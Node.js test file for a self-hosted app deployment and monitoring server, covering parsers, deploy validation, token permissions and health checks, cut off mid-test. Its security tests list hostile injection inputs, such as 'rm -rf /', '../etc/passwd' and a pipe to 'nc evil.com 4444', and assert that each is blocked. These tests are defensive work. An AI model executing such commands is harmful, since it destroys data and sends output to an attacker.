const { describe, it, afterEach } = require("node:test");
const assert = require("node:assert/strict");
const { createAppServer } = require("../server");
const {
  parseDfLine,
  parseMemInfo,
  parseProcNetDev,
  isAllowedService,
} = require("../src/monitor");
const {
  PHP_ROUTER_TEMPLATE,
  validateDeployRequest,
  timestampLogEntries,
  resolveTargetSubdir,
  planPythonRequirements,
  detectDjangoWsgi,
  detectGoPackageTarget,
  detectStack,
  isWordPressProject,
  ensureWpConfig,
  allocatePort,
  updateAppConfig,
  getAppDetail,
  parseSafeCommand,
} = require("../src/deployer");
const { inspectResponseBody, parsePreviewMeta, probeAppPreview, verifyLocalHttp } = require("../src/healthCheck");
const http = require("node:http");
const { createGistSync } = require("../src/gistSync");
const { addDeployToken, readTokenStore } = require("../src/tokens");
const redirectHandler = require("../redirect-vercel/api/index");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");

let activeServer = null;

afterEach(() => {
  if (activeServer) {
    activeServer.close();
    activeServer = null;
  }
  delete process.env.MONITOR_TOKEN;
});

async function startTestServer(deps = {}) {
  activeServer = createAppServer(deps);
  await new Promise((resolve) => activeServer.listen(0, "127.0.0.1", resolve));
  const { port } = activeServer.address();
  return `http://127.0.0.1:${port}`;
}

describe("monitor parsers", () => {
  it("parses df -h line correctly", () => {
    const parsed = parseDfLine("/dev/block/dm-0  103G   62G   41G  61% /data");
    assert.deepEqual(parsed, {
      size: "103G",
      used: "62G",
      avail: "41G",
      use_pct: "61%",
      use_pct_num: 61,
    });
    assert.equal(parseDfLine(""), null);
  });

  it("parses /proc/meminfo accurately", () => {
    const sample = [
      "MemTotal:        5867404 kB",
      "MemFree:          110868 kB",
      "MemAvailable:    2571728 kB",
      "Buffers:          165144 kB",
      "Cached:          2097232 kB",
    ].join("\n");
    const mem = parseMemInfo(sample);
    assert.equal(mem.total_mb, 5730);
    assert.equal(mem.free_mb, 2511);
    assert.ok(mem.used_pct > 50 && mem.used_pct < 60);
  });

  it("parses /proc/net/dev ignoring lo and dummy0", () => {
    const sample = [
      "Inter-| Receive | Transmit",
      "    lo: 1236444 1774 0 0 0 0 0 0 1236444 1774 0 0 0 0 0 0",
      "dummy0: 0 0 0 0 0 0 0 0 840 12 0 0 0 0 0 0",
      " wlan0: 144277041 132278 0 0 0 0 0 0 12311578 83666 0 0 0 0 0 0",
    ].join("\n");
    const net = parseProcNetDev(sample);
    assert.equal(net.rxBytes, 144277041);
    assert.equal(net.txBytes, 12311578);
    assert.deepEqual(net.interfaces, ["wlan0"]);
  });

  it("enforces strict service whitelist", () => {
    assert.equal(isAllowedService("wa-bot"), true);
    assert.equal(isAllowedService("server-monitor"), true);
    assert.equal(isAllowedService("wa-bot; rm -rf /"), false);
    assert.equal(isAllowedService("../etc/passwd"), false);
  });
});

describe("deploy request validation", () => {
  it("adds a UTC timestamp to each deployment log line", () => {
    const timestamp = new Date("2026-12-19T00:00:00.000Z");
    const entries = timestampLogEntries(["Preparing source\nInstalling dependencies\n"], timestamp);

    assert.deepEqual(entries, [
      "[2026-12-19T00:00:00.000Z] Preparing source",
      "[2026-12-19T00:00:00.000Z] Installing dependencies",
    ]);
  });

  it("blocks protected system apps and reserved ports", () => {
    const r1 = validateDeployRequest({
      name: "server-monitor",
      mode: "backend",
      port: 4000,
      source: "github",
      repoUrl: "https://github.com/user/repo.git",
    });
    assert.equal(r1.ok, false);
    assert.equal(r1.status, 403);

    const r2 = validateDeployRequest({
      name: "my-api",
      mode: "backend",
      port: 3000,
      source: "github",
      repoUrl: "https://github.com/user/repo.git",
    });
    assert.equal(r2.ok, false);
    assert.equal(r2.status, 400);
  });

  it("accepts valid backend GitHub deploy request with auto port and auto stack", () => {
    const r = validateDeployRequest({
      name: "doksli",
      source: "github",
      repoUrl: "https://github.com/user/doksli.git",
    });
    assert.equal(r.ok, true);
    assert.equal(r.config.name, "doksli");
    assert.equal(r.config.stack, "auto");
    assert.equal(r.config.port, "auto");
  });

  it("auto-detects Go, Rust, Python, PHP, Node backend, and Vite frontend", () => {
    const base = fs.mkdtempSync(path.join(os.tmpdir(), "detect-stack-"));
    try {
      const mk = (sub, files) => {
        const dir = path.join(base, sub);
        fs.mkdirSync(dir, { recursive: true });
        for (const [k, v] of Object.entries(files)) {
          fs.writeFileSync(path.join(dir, k), v);
        }
        return dir;
      };
      assert.equal(detectStack(mk("goapp", { "go.mod": "module x" })), "go");
      assert.equal(detectStack(mk("rustapp", { "Cargo.toml": "[package]\nname=\"r\"" })), "rust");
      assert.equal(detectStack(mk("pyapp", { "requirements.txt": "fastapi" })), "python");
      assert.equal(detectStack(mk("phpapp", { "index.php": "<?php echo 1;" })), "php");
      assert.equal(detectStack(mk("nodeapp", { "package.json": "{\"scripts\":{\"start\":\"node s.js\"}}", "s.js": "" })), "node-backend");
      assert.equal(detectStack(mk("viteapp", { "package.json": "{\"devDependencies\":{\"vite\":\"^6.0.0\"}}", "vite.config.ts": "" })), "node-frontend");
    } finally {
      fs.rmSync(base, { recursive: true, force: true });
    }
  });

  it("auto-allocates free ports starting at 4100 while skipping existing apps", async () => {
    const appsDir = fs.mkdtempSync(path.join(os.tmpdir(), "alloc-port-"));
    try {
      fs.mkdirSync(path.join(appsDir, "existing-app"), { recursive: true });
      fs.writeFileSync(
        path.join(appsDir, "existing-app", ".ratel-deploy.json"),
        JSON.stringify({ port: 4100 })
      );
      const reuse = await allocatePort("existing-app", "auto", appsDir);
      assert.equal(reuse.ok, true);
      assert.equal(reuse.port, 4100);

      const fresh = await allocatePort("new-app", "auto", appsDir);
      assert.equal(fresh.ok, true);
      assert.ok(fresh.port >= 4101);
    } finally {
      fs.rmSync(appsDir, { recursive: true, force: true });
    }
  });

  it("auto-selects backend/ or frontend/ folder in monorepo when target BE or FE is chosen", () => {
    const mono = fs.mkdtempSync(path.join(os.tmpdir(), "monorepo-"));
    try {
      fs.mkdirSync(path.join(mono, "backend"), { recursive: true });
      fs.mkdirSync(path.join(mono, "frontend"), { recursive: true });
      fs.writeFileSync(path.join(mono, "backend", "server.js"), "");
      fs.writeFileSync(path.join(mono, "frontend", "index.html"), "");

      const be = resolveTargetSubdir(mono, "backend", "");
      assert.equal(be.ok, true);
      assert.equal(be.autoSubdir, "backend");
      assert.equal(detectStack(be.dir, "auto", "backend"), "node-backend");

      const fe = resolveTargetSubdir(mono, "frontend", "");
      assert.equal(fe.ok, true);
      assert.equal(fe.autoSubdir, "frontend");
      assert.equal(detectStack(fe.dir, "auto", "frontend"), "node-frontend");
    } finally {
      fs.rmSync(mono, { recursive: true, force: true });
    }
  });

  it("maps torch/numpy/pillow/psycopg2 to Termux apt packages and detects Django WSGI", () => {
    const plan = planPythonRequirements(
      "django>=4.2\npsycopg2-binary>=2.9\ntorch>=2.0\ntorchvision>=0.15\nnumpy>=1.24\nPillow>=10.0\npytesseract>=0.3.10\n"
    );
    assert.deepEqual(plan.aptPackages.sort(), [
      "clang",
      "postgresql",
      "python-numpy",
      "python-pillow",
      "python-torch",
      "python-torchvision",
      "tesseract",
    ]);
    assert.deepEqual(plan.pipLines, ["django>=4.2", "psycopg2-binary>=2.9", "pytesseract>=0.3.10"]);

    const djDir = fs.mkdtempSync(path.join(os.tmpdir(), "django-"));
    try {
      fs.writeFileSync(path.join(djDir, "manage.py"), "");
      fs.mkdirSync(path.join(djDir, "config"), { recursive: true });
      fs.writeFileSync(path.join(djDir, "config", "wsgi.py"), "");
      assert.equal(detectDjangoWsgi(djDir), "config.wsgi:application");
      assert.equal(detectStack(djDir), "python");
    } finally {
      fs.rmSync(djDir, { recursive: true, force: true });
    }
  });
});

describe("HTTP endpoints", () => {
  it("serves GET /health with expected JSON schema", async () => {
    const base = await startTestServer();
    const res = await fetch(`${base}/health`);
    assert.equal(res.status, 200);
    const data = await res.json();
    assert.equal(data.status, "ok");
    assert.equal(data.device, "Ratel Cell");
    assert.ok(typeof data.memory.total_mb === "number");
  });

  it("serves GET /api/overview with network and history", async () => {
    const base = await startTestServer();
    const res = await fetch(`${base}/api/overview`);
    assert.equal(res.status, 200);
    const data = await res.json();
    assert.ok(data.network);
    assert.ok(Array.isArray(data.history));
  });

  it("rejects non-whitelisted log requests with 400", async () => {
    const base = await startTestServer();
    const res = await fetch(`${base}/api/logs/unknown-service`);
    assert.equal(res.status, 400);
  });

  it("protects POST /api/deploy and POST /api/services/:svc/restart with MONITOR_TOKEN", async () => {
    const base = await startTestServer({
      executeDeploy: (b) => ({ ok: true, app: { name: b.name } }),
      restartService: (svc) => ({ ok: true, service: svc }),
    });

    const resUnset = await fetch(`${base}/api/deploy`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ name: "demo" }),
    });
    assert.equal(resUnset.status, 403);

    process.env.MONITOR_TOKEN = "ratel-secret-xyz";

    const resNoAuth = await fetch(`${base}/api/deploy`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ name: "demo" }),
    });
    assert.equal(resNoAuth.status, 401);

    const resOk = await fetch(`${base}/api/deploy`, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        Authorization: "Bearer ratel-secret-xyz",
      },
      body: JSON.stringify({ name: "demo" }),
    });
    assert.equal(resOk.status, 200);
    const payload = await resOk.json();
    assert.equal(payload.ok, true);
  });

  it("serves static React dashboard at / and blocks path traversal", async () => {
    const base = await startTestServer();
    const resHome = await fetch(`${base}/`);
    assert.equal(resHome.status, 200);
    const html = await resHome.text();
    assert.match(html, /Ratel Cell Server Monitor/);

    const resTraversal = await fetch(`${base}/../package.json`);
    assert.ok(resTraversal.status === 403 || resTraversal.status === 404);
  });
});

describe("gist sync and vercel redirect", () => {
  it("syncs changed tunnel URLs to GitHub Gist and skips unchanged", async () => {
    const tmpFile = path.join(os.tmpdir(), `tunnel-test-${Date.now()}.json`);
    fs.writeFileSync(
      tmpFile,
      JSON.stringify({
        updated_at: "2026-12-11T09:00:00Z",
        tunnels: {
          server_monitor: { public_url: "https://one.trycloudflare.com" },
          wa_bot: { public_url: "https://two.trycloudflare.com" },
        },
      })
    );

    let calls = 0;
    const sync = createGistSync({
      tunnelFile: tmpFile,
      gistId: "abc123",
      token: "ghp_mock",
      fetchFn: async () => {
        calls += 1;
        return { ok: true, status: 200 };
      },
    });

    try {
      const r1 = await sync.syncOnce();
      assert.equal(r1.ok, true);
      assert.equal(calls, 1);

      const r2 = await sync.syncOnce();
      assert.equal(r2.skipped, true);
      assert.equal(r2.reason, "unchanged");
      assert.equal(calls, 1);
    } finally {
      fs.rmSync(tmpFile, { force: true });
    }
  });

  it("redirects to live HTTPS tunnel URL from Gist", async () => {
    const origFetch = globalThis.fetch;
    process.env.GIST_ID = "abc123";
    globalThis.fetch = async () => ({
      ok: true,
      status: 200,
      json: async () => ({
        files: {
          "ratel-urls.json": {
            content: JSON.stringify({
              server_monitor: "https://live-monitor.trycloudflare.com",
              wa_bot: "https://live-bot.trycloudflare.com",
            }),
          },
        },
      }),
    });

    try {
      const headers = {};
      const res = {
        statusCode: 0,
        setHeader(k, v) {
          headers[k.toLowerCase()] = v;
        },
        end() {},
      };
      await redirectHandler({ url: "/" }, res);
      assert.equal(res.statusCode, 302);
      assert.equal(headers.location, "https://live-monitor.trycloudflare.com/");
    } finally {
      globalThis.fetch = origFetch;
      delete process.env.GIST_ID;
    }
  });
});

describe("root vs one-time deploy tokens", () => {
  it("consumes 1x deploy token after deploy while keeping root token reusable", async () => {
    const tmpTokens = path.join(os.tmpdir(), `deploy-tokens-${Date.now()}.json`);
    process.env.MONITOR_TOKEN = "root-master-token";
    const added = addDeployToken("once-pass-123", tmpTokens);
    assert.equal(added.ok, true);

    const base = await startTestServer({
      tokenFile: tmpTokens,
      executeDeploy: (b) => ({ ok: true, app: { name: b.name } }),
      restartService: (svc) => ({ ok: true, service: svc }),
    });

    try {
      // 1x deploy token fails on restart (root-only)
      const restartWithDeploy = await fetch(`${base}/api/services/wa-bot/restart`, {
        method: "POST",
        headers: { Authorization: "Bearer once-pass-123" },
      });
      assert.equal(restartWithDeploy.status, 403);

      // 1x deploy token succeeds once on deploy
      const d1 = await fetch(`${base}/api/deploy`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Authorization: "Bearer once-pass-123",
        },
        body: JSON.stringify({ name: "app-one" }),
      });
      assert.equal(d1.status, 200);
      const b1 = await d1.json();
      assert.equal(b1.token_consumed, true);

      // Same 1x deploy token is rejected on second deploy
      const d2 = await fetch(`${base}/api/deploy`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Authorization: "Bearer once-pass-123",
        },
        body: JSON.stringify({ name: "app-two" }),
      });
      assert.equal(d2.status, 403);

      // Root token still works repeatedly for both deploy and restart
      const dRoot = await fetch(`${base}/api/deploy`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Authorization: "Bearer root-master-token",
        },
        body: JSON.stringify({ name: "app-three" }),
      });
      assert.equal(dRoot.status, 200);
      const bRoot = await dRoot.json();
      assert.equal(bRoot.token_consumed, false);

      const store = readTokenStore(tmpTokens);
      assert.equal(store[0].used, true);
      assert.equal(store[0].used_for, "app-one");
    } finally {
      fs.rmSync(tmpTokens, { recursive: true, force: true });
    }
  });
});

describe("project manage detail and settings", () => {
  it("reads project detail and updates config + .env safely", async () => {
    const tmpApps = fs.mkdtempSync(path.join(os.tmpdir(), "manage-apps-"));
    const prevAppsDir = process.env.APPS_DIR;
    process.env.APPS_DIR = tmpApps;

    try {
      const projDir = path.join(tmpApps, "demo-proj");
      fs.mkdirSync(projDir, { recursive: true });
      fs.writeFileSync(
        path.join(projDir, ".ratel-deploy.json"),
        JSON.stringify({ name: "demo-proj", stack: "python", port: 4105, status: "ready", source: "github" })
      );

      const upd = await updateAppConfig("demo-proj", {
        port: 4110,
        target: "backend",
        branch: "develop",
        envText: "DEBUG=false\nPORT=4110",
      });
      assert.equal(upd.ok, true);
      assert.equal(upd.project.port, 4110);
      assert.equal(upd.project.branch, "develop");

      const detail = getAppDetail("demo-proj", [], [], true);
      assert.equal(detail.ok, true);
      assert.equal(detail.project.port, 4110);
      assert.match(detail.project.env_text, /DEBUG=false/);

      const coreBlocked = await updateAppConfig("server-monitor", { port: 4200 });
      assert.equal(coreBlocked.ok, false);
      assert.equal(coreBlocked.status, 403);

      // wa-bot is treated as a normal app (not core), configurable by Root including port 7860
      fs.mkdirSync(path.join(tmpApps, "wa-bot"), { recursive: true });
      const waUpd = await updateAppConfig("wa-bot", { port: 7860, description: "WhatsApp Bot" });
      assert.equal(waUpd.ok, true);
      assert.equal(waUpd.project.port, 7860);
      const waDetail = getAppDetail("wa-bot", [], [], true);
      assert.equal(waDetail.project.protected, false);
    } finally {
      if (prevAppsDir === undefined) delete process.env.APPS_DIR;
      else process.env.APPS_DIR = prevAppsDir;
      fs.rmSync(tmpApps, { recursive: true, force: true });
    }
  });
});

describe("universal buildpack diagnostics & healthCheck", () => {
  it("detects mixed content, SQLSTATE, PHP fatal errors, and Django DisallowedHost", () => {
    const w1 = inspectResponseBody(200, '<link href="http://demo.trycloudflare.com/app.css">');
    assert.ok(w1.some((w) => /Mixed-content/i.test(w)));

    const w2 = inspectResponseBody(500, "SQLSTATE[HY000] [2002] Connection refused");
    assert.ok(w2.some((w) => /SQLSTATE/i.test(w)));
    assert.ok(w2.some((w) => /HTTP 500/i.test(w)));

    const w3 = inspectResponseBody(200, "Fatal error: Uncaught Error: Failed opening required");
    assert.ok(w3.some((w) => /fatal error/i.test(w)));

    const w4 = inspectResponseBody(400, "DisallowedHost at /");
    assert.ok(w4.some((w) => /DisallowedHost/i.test(w)));

    const w5 = inspectResponseBody(
      200,
      "<br />\n<b>Deprecated</b>:  Constant PDO::MYSQL_ATTR_SSL_CA is deprecated since 8.5 in <b>/data/apps/demo/config/database.php</b> on line <b>62</b><br />\n<!DOCTYPE html>"
    );
    assert.ok(w5.some((w) => /deprecation\/warning\/notice/i.test(w)));

    const ok = inspectResponseBody(200, "<html><head><link href='/app.css'></head><body>OK</body></html>");
    assert.deepEqual(ok, []);
  });

  it("verifies live HTTP server health and measures latency", async () => {
    const srv = http.createServer((_req, res) => {
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end("<h1>Healthy</h1>");
    });
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const { port } = srv.address();
    try {
      const report = await verifyLocalHttp(port, { maxAttempts: 3, intervalMs: 50 });
      assert.equal(report.ok, true);
      assert.equal(report.reachable, true);
      assert.equal(report.http_status, 200);
      assert.deepEqual(report.warnings, []);
    } finally {
      srv.close();
    }
  });

  it("detects Go cmd/ entrypoint and extended Termux Python packages", () => {
    const goDir = fs.mkdtempSync(path.join(os.tmpdir(), "go-cmd-"));
    try {
      fs.mkdirSync(path.join(goDir, "cmd", "api"), { recursive: true });
      fs.writeFileSync(path.join(goDir, "cmd", "api", "main.go"), "package main");
      assert.equal(detectGoPackageTarget(goDir), "./cmd/api");
    } finally {
      fs.rmSync(goDir, { recursive: true, force: true });
    }

    const plan = planPythonRequirements("cryptography>=42\nscipy\nlxml\nbcrypt\nopencv-python-headless==4.13\n");
    assert.ok(plan.aptPackages.includes("python-cryptography"));
    assert.ok(plan.aptPackages.includes("python-scipy"));
    assert.ok(plan.aptPackages.includes("python-lxml"));
    assert.ok(plan.aptPackages.includes("python-bcrypt"));
    assert.equal(plan.warnings.length, 1);
  });

  it("blocks shell injection and dangerous binaries in command overrides", () => {
    const ok1 = parseSafeCommand("npm run build");
    assert.equal(ok1.ok, true);
    assert.equal(ok1.bin, "npm");
    assert.deepEqual(ok1.args, ["run", "build"]);

    const ok2 = parseSafeCommand('node dist/server.js --mode "prod"');
    assert.equal(ok2.ok, true);
    assert.equal(ok2.bin, "node");
    assert.deepEqual(ok2.args, ["dist/server.js", "--mode", "prod"]);

    for (const bad of [
      "npm install; rm -rf /",
      "node app.js && whoami",
      "npm run build | nc evil.com 4444",
      "$(id)",
      "sh -c 'echo hi'",
      "curl https://evil.test/x",
      "/bin/bash",
      "../escape",
    ]) {
      const r = parseSafeCommand(bad);
      assert.equal(r.ok, false, `Expected command to be blocked: ${bad}`);
    }
  });

  it("extracts HTML title, X-Frame-Options, and JSON snippet in live preview probe", async () => {
    const htmlMeta = parsePreviewMeta(
      { "content-type": "text/html; charset=utf-8", "x-frame-options": "SAMEORIGIN" },
      '<html><head><title>Portal Karanganyar</title><meta name="description" content="Official portal"></head></html>'
    );
    assert.equal(htmlMeta.is_html, true);
    assert.equal(htmlMeta.frame_allowed, false);
    assert.equal(htmlMeta.title, "Portal Karanganyar");
    assert.equal(htmlMeta.description, "Official portal");

    const srv = http.createServer((_req, res) => {
      res.writeHead(200, { "Content-Type": "application/json" });
      res.end(JSON.stringify({ service: "demo-api", ok: true }));
    });
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const { port } = srv.address();
    try {
      const prev = await probeAppPreview(port, "/health");
      assert.equal(prev.reachable, true);
      assert.equal(prev.http_status, 200);
      assert.equal(prev.is_html, false);
      assert.match(prev.snippet, /demo-api/);
      assert.deepEqual(prev.warnings, []);
    } finally {
      srv.close();
    }
  });

  it("persists extended Vercel-style settings and enforces Root-only auth on /config and /expose", async () => {
    const tmpApps = fs.mkdtempSync(path.join(os.tmpdir(), "vc-cfg-"));
    const tmpTokens = path.join(os.tmpdir(), `vc-tok-${Date.now()}.json`);
    const prevAppsDir = process.env.APPS_DIR;
    process.env.APPS_DIR = tmpApps;
    process.env.MONITOR_TOKEN = "root-secret-xyz";
    addDeployToken("deploy-once-abc", tmpTokens);

    try {
      const projDir = path.join(tmpApps, "demo-web");
      fs.mkdirSync(projDir, { recursive: true });
      fs.writeFileSync(
        path.join(projDir, ".ratel-deploy.json"),
        JSON.stringify({ name: "demo-web", stack: "node-frontend", port: 4120, status: "ready", source: "github" })
      );

      // Extended config update works and rejects unsafe values
      const badOut = await updateAppConfig("demo-web", { outputDir: "../../etc" });
      assert.equal(badOut.ok, false);
      const badHealth = await updateAppConfig("demo-web", { healthPath: "no-leading-slash" });
      assert.equal(badHealth.ok, false);
      const badCmd = await updateAppConfig("demo-web", { buildCmd: "npm run build && rm -rf /" });
      assert.equal(badCmd.ok, false);

      const good = await updateAppConfig("demo-web", {
        description: "Official portal frontend",
        installCmd: "npm ci",
        buildCmd: "npm run build",
        outputDir: "dist",
        startCmd: "node _static_server.js",
        healthPath: "/healthz",
        autoExpose: false,
      });
      assert.equal(good.ok, true);
      assert.equal(good.project.description, "Official portal frontend");
      assert.equal(good.project.install_cmd, "npm ci");
      assert.equal(good.project.output_dir, "dist");
      assert.equal(good.project.health_path, "/healthz");
      assert.equal(good.project.auto_expose, false);

      // HTTP security: 1x deploy token MUST be blocked (403) on /config and /expose
      const base = await startTestServer({
        tokenFile: tmpTokens,
        exposeExistingApp: () => ({ ok: true, public_url: "https://demo.trycloudflare.com" }),
        getAppPreview: async () => ({ ok: true, preview: { reachable: true, http_status: 200, is_html: true, frame_allowed: true } }),
      });

      const cfgWith1x = await fetch(`${base}/api/apps/demo-web/config`, {
        method: "PUT",
        headers: { "Content-Type": "application/json", Authorization: "Bearer deploy-once-abc" },
        body: JSON.stringify({ description: "hijack" }),
      });
      assert.equal(cfgWith1x.status, 403);

      const expWith1x = await fetch(`${base}/api/apps/demo-web/expose`, {
        method: "POST",
        headers: { Authorization: "Bearer deploy-once-abc" },
      });
      assert.equal(expWith1x.status, 403);

      const cfgWithRoot = await fetch(`${base}/api/apps/demo-web/config`, {
        method: "PUT",
        headers: { "Content-Type": "application/json", Authorization: "Bearer root-secret-xyz" },
        body: JSON.stringify({ description: "Updated by root" }),
      });
      assert.equal(cfgWithRoot.status, 200);
      assert.equal(cfgWithRoot.headers.get("x-content-type-options"), "nosniff");
      assert.equal(cfgWithRoot.headers.get("referrer-policy"), "no-referrer");

      const prevRes = await fetch(`${base}/api/apps/demo-web/preview`);
      assert.equal(prevRes.status, 200);
      const prevJson = await prevRes.json();
      assert.equal(prevJson.preview.reachable, true);
    } finally {
      if (prevAppsDir === undefined) delete process.env.APPS_DIR;
      else process.env.APPS_DIR = prevAppsDir;
      fs.rmSync(tmpApps, { recursive: true, force: true });
      fs.rmSync(tmpTokens, { force: true });
    }
  });

  it("enforces full scoped token lifecycle, per-token permissions, anti-takeover, and auto-release on delete", async () => {
    const tmpApps = fs.mkdtempSync(path.join(os.tmpdir(), "rbac-apps-"));
    const tmpTokens = path.join(os.tmpdir(), `rbac-tok-${Date.now()}.json`);
    const prevAppsDir = process.env.APPS_DIR;
    process.env.APPS_DIR = tmpApps;
    process.env.MONITOR_TOKEN = "root-master-rbac";

    // Pre-existing app owned by Root/other user
    fs.mkdirSync(path.join(tmpApps, "other-app"), { recursive: true });
    fs.writeFileSync(
      path.join(tmpApps, "other-app", ".ratel-deploy.json"),
      JSON.stringify({ name: "other-app", stack: "node-backend", port: 4130, status: "ready", source: "github" })
    );
    fs.writeFileSync(path.join(tmpApps, "other-app", ".env"), "SECRET=root_only\n");

    const base = await startTestServer({
      tokenFile: tmpTokens,
      executeDeploy: (b) => {
        const dir = path.join(tmpApps, b.name);
        fs.mkdirSync(dir, { recursive: true });
        fs.writeFileSync(
          path.join(dir, ".ratel-deploy.json"),
          JSON.stringify({ name: b.name, stack: "node-backend", port: 4131, status: "ready", source: "github" })
        );
        fs.writeFileSync(path.join(dir, ".env"), "APP_SECRET=scoped_ok\n");
        return { ok: true, app: { name: b.name } };
      },
      redeployApp: (name) => ({ ok: true, app: { name } }),
      runAppAction: (name, action) => ({ ok: true, service: name, action }),
      exposeExistingApp: (name) => ({ ok: true, public_url: `https://${name}.trycloudflare.com` }),
      deleteDeployedApp: (name) => {
        fs.rmSync(path.join(tmpApps, name), { recursive: true, force: true });
        return { ok: true, deleted: name };
      },
    });

    try {
      // 1. Root creates a scoped token via Web API
      const createRes = await fetch(`${base}/api/tokens`, {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: "Bearer root-master-rbac" },
        body: JSON.stringify({ label: "Client A", autoGenerate: true }),
      });
      assert.equal(createRes.status, 201);
      const created = await createRes.json();
      assert.equal(created.ok, true);
      const userTok = created.entry.token;
      const tokId = created.entry.id;
      assert.equal(created.entry.status, "available");

      // 2. Non-root token CANNOT access /api/tokens
      const listByUser = await fetch(`${base}/api/tokens`, {
        headers: { Authorization: `Bearer ${userTok}` },
      });
      assert.equal(listByUser.status, 403);

      // 3. Unbound user token CANNOT overwrite existing other-app (anti-takeover!)
      const hijack = await fetch(`${base}/api/deploy`, {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${userTok}` },
        body: JSON.stringify({ name: "other-app" }),
      });
      assert.equal(hijack.status, 403);

      // 4. Unbound user token deploys its own new project 'client-app-1'
      const dep1 = await fetch(`${base}/api/deploy`, {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${userTok}` },
        body: JSON.stringify({ name: "client-app-1" }),
      });
      assert.equal(dep1.status, 200);
      const dep1Json = await dep1.json();
      assert.equal(dep1Json.token_bound_project, "client-app-1");

      // 5. Deploy authority for another project is now REVOKED while client-app-1 exists
      const dep2Blocked = await fetch(`${base}/api/deploy`, {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${userTok}` },
        body: JSON.stringify({ name: "client-app-2" }),
      });
      assert.equal(dep2Blocked.status, 403);

      // 6. Bound token CAN configure, view .env, redeploy, restart, expose ONLY client-app-1
      const ownDetail = await (
        await fetch(`${base}/api/apps/client-app-1`, { headers: { Authorization: `Bearer ${userTok}` } })
      ).json();
      assert.match(ownDetail.project.env_text, /scoped_ok/);

      const ownCfg = await fetch(`${base}/api/apps/client-app-1/config`, {
        method: "PUT",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${userTok}` },
        body: JSON.stringify({ description: "My own app" }),
      });
      assert.equal(ownCfg.status, 200);

      const ownAct = await fetch(`${base}/api/apps/client-app-1/action`, {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${userTok}` },
        body: JSON.stringify({ action: "restart" }),
      });
      assert.equal(ownAct.status, 200);

      // 7. Bound token CANNOT touch other-app (.env hidden, config/action/expose/delete all 403)
      const otherDetail = await (
        await fetch(`${base}/api/apps/other-app`, { headers: { Authorization: `Bearer ${userTok}` } })
      ).json();
      assert.equal(otherDetail.project.env_text, null);

      const otherCfg = await fetch(`${base}/api/apps/other-app/config`, {
        method: "PUT",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${userTok}` },
        body: JSON.stringify({ description: "hacked" }),
      });
      assert.equal(otherCfg.status, 403);

      const otherDel = await fetch(`${base}/api/deploy/apps/other-app`, {
        method: "DELETE",
        headers: { Authorization: `Bearer ${userTok}` },
      });
      assert.equal(otherDel.status, 403);

      // 7b. Non-root token can NEVER configure, deploy, or touch wa-bot (Root-only)
      const waCfgByUser = await fetch(`${base}/api/apps/wa-bot/config`, {
        method: "PUT",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${userTok}` },
        body: JSON.stringify({ description: "nope" }),
      });
      assert.equal(waCfgByUser.status, 403);

      // 8. Root toggles can_edit_config=false -> scoped token immediately blocked from editing own config
      const updPerm = await fetch(`${base}/api/tokens/${tokId}`, {
        method: "PUT",
        headers: { "Content-Type": "application/json", Authorization: "Bearer root-master-rbac" },
        body: JSON.stringify({ permissions: { can_edit_config: false } }),
      });
      assert.equal(updPerm.status, 200);

      const blockedCfg = await fetch(`${base}/api/apps/client-app-1/config`, {
        method: "PUT",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${userTok}` },
        body: JSON.stringify({ description: "blocked now" }),
      });
      assert.equal(blockedCfg.status, 403);

      // 9. Scoped token deletes client-app-1 -> token is AUTO-RELEASED and can deploy client-app-2!
      const delOwn = await fetch(`${base}/api/deploy/apps/client-app-1`, {
        method: "DELETE",
        headers: { Authorization: `Bearer ${userTok}` },
      });
      assert.equal(delOwn.status, 200);
      const delJson = await delOwn.json();
      assert.equal(delJson.tokens_released, 1);

      const dep2NowOk = await fetch(`${base}/api/deploy`, {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${userTok}` },
        body: JSON.stringify({ name: "client-app-2" }),
      });
      assert.equal(dep2NowOk.status, 200);

      // 10. Root revokes token -> immediately rejected on /api/auth/check
      await fetch(`${base}/api/tokens/${tokId}`, {
        method: "PUT",
        headers: { "Content-Type": "application/json", Authorization: "Bearer root-master-rbac" },
        body: JSON.stringify({ revoked: true }),
      });
      const checkRevoked = await fetch(`${base}/api/auth/check`, {
        method: "POST",
        headers: { Authorization: `Bearer ${userTok}` },
      });
      assert.equal(checkRevoked.status, 403);
    } finally {
      if (prevAppsDir === undefined) delete process.env.APPS_DIR;
      else process.env.APPS_DIR = prevAppsDir;
      fs.rmSync(tmpApps, { recursive: true, force: true });
      fs.rmSync(tmpTokens, { recursive: true, force: true });
    }
  });
});

describe("WordPress auto-deploy support", () => {
  it("detects WordPress projects accurately within php stack", () => {
    const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), "ratel-wp-detect-"));
    try {
      const wpDir = path.join(tmpRoot, "wp-site");
      fs.mkdirSync(path.join(wpDir, "wp-includes"), { recursive: true });
      fs.writeFileSync(path.join(wpDir, "index.php"), "<?php // wp", "utf8");
      fs.writeFileSync(path.join(wpDir, "wp-login.php"), "<?php // login", "utf8");
      fs.writeFileSync(path.join(wpDir, "wp-includes", "version.php"), "<?php $wp_version = '6.7';", "utf8");

      const plainPhp = path.join(tmpRoot, "plain-php");
      fs.mkdirSync(plainPhp, { recursive: true });
      fs.writeFileSync(path.join(plainPhp, "index.php"), "<?php echo 'hi';", "utf8");

      assert.equal(detectStack(wpDir), "php");
      assert.equal(isWordPressProject(wpDir), true);
